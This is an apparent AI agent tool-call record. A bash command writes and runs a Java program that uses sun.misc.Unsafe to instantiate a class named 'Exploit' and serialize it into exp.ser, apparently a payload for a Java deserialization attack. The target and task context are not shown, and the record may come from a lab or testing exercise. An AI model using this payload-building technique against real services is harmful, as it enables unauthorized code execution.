# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp/exp\n# Java 11 single-file source launcher: java can compile \u0026 run source directly\n\ncat \u003e Ser.java \u003c\u003c 'JEOF'\nimport java.io.*;\nimport java.lang.reflect.*;\npublic class Ser {\n    public static void main(String[] a) throws Exception {\n        Class\u003c?\u003e c = Class.forName(\"Exploit\");\n        Field f = sun.misc.Unsafe.class.getDeclaredField(\"theUnsafe\");\n        f.setAccessible(true);\n        sun.misc.Unsafe u = (sun.misc.Unsafe) f.get(null);\n        Object o = u.allocateInstance(c);\n        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(\"exp.ser\"));\n        oos.writeObject(o);\n        oos.close();\n        System.out.println(\"serialized OK\");\n    }\n}\nJEOF\n\n# Compile both with java source launcher (Java 11 supports direct run from source, will produce classes in memory)\n# For persistent class output use `java Ser.java` won't create .class; but we can serialize in-memory with Exploit.class already present via Class.forName on classpath\n\njava -cp . Ser.java 2\u003e\u00261 | head -10\nls -la exp.ser 2\u003e/dev/null\n# fallback: jshell absent, but `java -cp . Ser` needs Ser.class. Java 11 single-file: `java Ser.java` works with classpath.\n","timeout":60},"identifier":"java_api_ser_compile"}
```

